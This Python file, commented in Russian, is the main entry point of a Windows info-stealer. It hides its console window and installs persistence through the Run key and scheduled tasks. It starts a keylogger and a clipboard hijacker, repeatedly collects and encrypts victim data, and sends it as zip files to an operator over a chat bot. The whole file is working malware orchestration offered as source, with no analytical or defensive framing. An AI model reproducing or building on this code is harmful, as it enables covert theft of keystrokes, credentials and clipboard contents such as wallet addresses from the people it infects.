# main.py
import asyncio
import threading
import time
import os
import sys
import signal
import ctypes

from utils import hide_console, hwid
from persistence import install
from keylogger import KeyLogger
from clipper import Clipper
import collector
import encryption
import sender
import bot as botmod
from config import ADMIN_ID, validate


# защита от повторного запуска
MUTEX_NAME = f"Global\\StealerMutex_{hwid()}"

def acquire_single_instance() -> bool:
    try:
        kernel32 = ctypes.windll.kernel32
        handle = kernel32.CreateMutexW(None, False, MUTEX_NAME)
        if kernel32.GetLastError() == 183:  # ERROR_ALREADY_EXISTS
            return False
        return True
    except Exception:
        return True


def cycle():
    """цикл сбора каждые interval минут"""
    while collector._state["running"]:
        try:
            data = collector.collect_all()
            if collector._state["encrypt"]:
                data = encryption.encrypt(data)
            asyncio.run(
                sender.send_zip(botmod.bot, ADMIN_ID, data, "cycle")
            )
        except Exception:
            pass
        interval = collector._state["interval"]
        # спим короткими отрезками, чтобы стоп-команда сработала быстро
        for _ in range(interval * 60):
            if not collector._state["running"]:
                break
            time.sleep(1)


def shutdown(signum, frame):
    """graceful shutdown"""
    try:
        collector.set_running(False)
        collector._kl.stop()
    except Exception:
        pass
    os._exit(0)


def main():
    # 1. валидация .env
    validate()

    # 2. single instance
    if not acquire_single_instance():
        return

    # 3. скрыть консоль
    hide_console()

    # 4. persistence (hidden+system, Run, schtasks)
    try:
        install()
    except Exception:
        pass

    # 5. сигналы
    signal.signal(signal.SIGINT, shutdown)
    signal.signal(signal.SIGTERM, shutdown)

    # 6. старт сборщика + кейлоггер + клиппер
    collector.set_running(True)
    collector._kl.start()

    kl = KeyLogger()
    kl.start()

    cl = Clipper()
    cl.start()

    # 7. фоновый цикл
    threading.Thread(target=cycle, daemon=True).start()

    # 8. бот (blocking)
    try:
        asyncio.run(botmod.start_bot())
    except KeyboardInterrupt:
        shutdown(0, None)


if __name__ == "__main__":
    main()
